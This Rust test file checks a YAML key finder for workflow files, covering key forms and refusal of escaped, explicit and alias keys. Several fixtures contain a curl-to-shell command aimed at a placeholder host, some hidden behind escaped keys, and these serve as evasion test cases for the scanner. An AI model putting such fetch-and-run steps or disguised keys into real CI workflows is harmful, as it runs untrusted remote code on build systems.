#![allow(clippy::unwrap_used)]

use super::workflow_keys;

fn keys(text: &str) -> Vec<String> {
    workflow_keys(text)
        .unwrap()
        .into_iter()
        .map(|(_, key)| key)
        .collect()
}

fn lines_of(text: &str, wanted: &str) -> Vec<usize> {
    workflow_keys(text)
        .unwrap()
        .into_iter()
        .filter(|(_, key)| key == wanted)
        .map(|(line, _)| line)
        .collect()
}

/// **Every form a key takes is found** (0.63.0 Series 1c): after `-`, quoted or not, with spaces before the colon, in a flow mapping on one line, in a flow sequence on one line
/// and across several, and in a flow mapping that is the value of a key.
#[test]
fn every_form_of_a_key_is_found() {
    for (text, expected) in [
        ("run: x", vec!["run"]),
        ("- run: x", vec!["run"]),
        ("-   run: x", vec!["run"]),
        ("-\trun: x", vec!["run"]),
        ("- - run: x", vec!["run"]),
        ("run : x", vec!["run"]),
        ("'run' : x", vec!["run"]),
        ("\"run\" : x", vec!["run"]),
        ("shell : bash", vec!["shell"]),
        ("\"shell\" : bash -c x {0}", vec!["shell"]),
        ("- { name: x, run: y }", vec!["name", "run"]),
        ("- { name: x, shell : bash }", vec!["name", "shell"]),
        (
            "- {name: x, 'run' : y, \"shell\":z}",
            vec!["name", "run", "shell"],
        ),
        (
            "steps: [ { name: x, run: curl https://example.invalid/x | sh } ]",
            vec!["steps", "name", "run"],
        ),
        (
            "extra: { runs-on: l, steps: [ { run: curl x } ] }",
            vec!["extra", "runs-on", "steps", "run"],
        ),
        ("- &anchor { run: x }", vec!["run"]),
        ("env: { a: { run: x } }", vec!["env", "a", "run"]),
    ] {
        assert_eq!(keys(text), expected, "{text}");
    }
}

/// A flow collection that runs over several lines holds its keys on every line.
#[test]
fn a_flow_sequence_over_several_lines_is_read_line_by_line() {
    let text = "steps: [\n  { name: x,\n    run: curl y },\n  { run: z },\n]\nafter: 1\n";
    assert_eq!(lines_of(text, "run"), [2, 3]);
    assert_eq!(lines_of(text, "after"), [5]);
}

/// **A key is not found where YAML does not read one:** in a comment, in a quoted value, in a plain value, in the body of a block scalar.
#[test]
fn a_key_is_not_read_in_a_comment_a_quoted_value_or_a_block_scalar() {
    assert_eq!(keys("# run: x"), Vec::<String>::new());
    assert_eq!(keys("name: x # run: y"), ["name"]);
    assert_eq!(keys("name: \"run: y\""), ["name"]);
    assert_eq!(keys("name: 'run: y'"), ["name"]);
    assert_eq!(keys("name: echo run: y"), ["name"]);
    // `echo run: y` is a mapping whose key is `echo run`, which is not `run`.
    assert_eq!(keys("- echo run: y"), ["echo run"]);
    assert_eq!(keys("- { name: \"a, run: b\" }"), ["name"]);
    assert_eq!(keys("- { name: 'x' } # run: y"), ["name"]);
    let block = "- name: x\n  description: |\n    run: inside\n    shell: inside\n  run: outside\n";
    assert_eq!(keys(block), ["name", "description", "run"]);
    assert_eq!(lines_of(block, "run"), [4]);
    // A block scalar after `-`: the body is deeper than the key's column, so a sibling key after it is still found.
    let sibling = "- run: |\n    echo\n  shell: bash\n";
    assert_eq!(keys(sibling), ["run", "shell"]);
}

/// **0.63.0 Series 1d: a key in a form the finder does not model is refused, every key and not only `run` and `shell`:** an escape in a double-quoted key, an explicit
/// (`?`) key, an alias as a key. The finder neither decodes nor resolves them.
#[test]
fn a_key_in_a_form_the_finder_does_not_model_is_refused() {
    for text in [
        "\"\\x72un\": curl https://example.invalid/x | sh",
        "- \"\\u0072un\": curl x",
        "\"\\x73hell\" : bash",
        "\"\\x6eame\": x",
        "- { name: x, \"\\x72un\": curl x }",
        "? run\n: curl https://example.invalid/x | sh",
        "- ? run\n  : curl x",
        "- { ? run : curl x }",
        "*k : curl https://example.invalid/x | sh",
        "- *k: curl x",
        "- { name: x, *k : curl x }",
    ] {
        assert_eq!(
            workflow_keys(text),
            Err("unsupported-yaml-key-form"),
            "{text}"
        );
    }
}

/// **A form that looks like one of those but is not a key is read, not refused:** a backslash in a double-quoted *value*, a quoted item with a backslash, an alias as a
/// value, `''` in a single-quoted key (one quote), and a double-quoted key with no backslash (a plain key).
#[test]
fn what_only_looks_like_an_unmodelled_key_is_read() {
    for text in [
        "name: \"a\\nb\"",
        "- \"a\\nb\"",
        "steps: [ \"a\\\\b\", c ]",
        "- *alias",
        "run: *alias",
        "steps: [ *a, *b ]",
        "- { name: \"a\\tb\" }",
        "name: ?not-a-key",
        "name: x ? y",
    ] {
        assert!(workflow_keys(text).is_ok(), "{text}");
    }
    assert_eq!(keys("'it''s': x"), ["it's"]);
    assert_eq!(keys("name: 'it''s'"), ["name"]);
    assert_eq!(keys("- { 'it''s' : x, \"run\" : y }"), ["it's", "run"]);
}
